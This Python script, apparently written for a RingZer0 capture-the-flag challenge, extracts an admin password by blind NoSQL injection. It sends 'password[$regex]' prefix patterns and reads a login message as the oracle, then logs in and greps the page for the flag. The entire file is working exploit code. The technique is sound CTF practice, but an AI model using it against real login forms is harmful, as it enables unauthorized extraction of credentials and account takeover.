#!/usr/bin/env python3
import re
import string
import time
from pathlib import Path
from urllib.parse import urlencode
from urllib.request import Request, urlopen

BASE = "http://challenges.ringzer0ctf.com:10309/"
OUT = Path(__file__).resolve().parent / "blind_admin_password"
OUT.mkdir(exist_ok=True)

PRIMARY = string.ascii_letters + string.digits + "_-{}@!#$%^&*().,:;+=/[]"
FALLBACK = "".join(chr(i) for i in range(32, 127))

def post_form(fields):
    data = urlencode(fields).encode()
    req = Request(
        BASE,
        data=data,
        headers={
            "User-Agent": "codex-ctf-blind-nosql/1.0",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    with urlopen(req, timeout=12) as resp:
        body = resp.read().decode("utf-8", "replace")
        return body

def oracle_password_regex(pattern: str) -> bool:
    body = post_form({"username": "admin", "password[$regex]": pattern})
    return "Welcome. Keep looking" in body

def exact_login(password: str):
    body = post_form({"username": "admin", "password": password})
    return body

def regex_escape(c: str) -> str:
    return re.escape(c)

def main():
    prefix = ""
    transcript = OUT / "transcript.txt"
    while True:
        found = None
        for alphabet_name, alphabet in [("primary", PRIMARY), ("fallback", FALLBACK)]:
            for ch in alphabet:
                pat = "^" + re.escape(prefix + ch)
                ok = oracle_password_regex(pat)
                with transcript.open("a", encoding="utf-8") as f:
                    f.write(f"{time.time():.3f}\t{alphabet_name}\t{prefix!r}\t{ch!r}\t{ok}\n")
                if ok:
                    found = ch
                    break
            if found is not None:
                break
        if found is None:
            print(f"No next char after prefix={prefix!r}")
            break
        prefix += found
        print(f"prefix={prefix!r}")
        body = exact_login(prefix)
        (OUT / f"exact_{len(prefix):02d}.html").write_text(body, encoding="utf-8")
        flags = re.findall(r"FLAG-[A-Za-z0-9_{}@!#%:;.,+=/\\-]+", body)
        if flags:
            print(f"PASSWORD {prefix}")
            for flag in flags:
                print(f"FLAG-HIT {flag}")
            break
        if not oracle_password_regex("^" + re.escape(prefix) + "$"):
            continue
        print(f"Exact regex match for password={prefix!r}; scalar login did not show flag")
        print(body[:1000])
        break

if __name__ == "__main__":
    main()
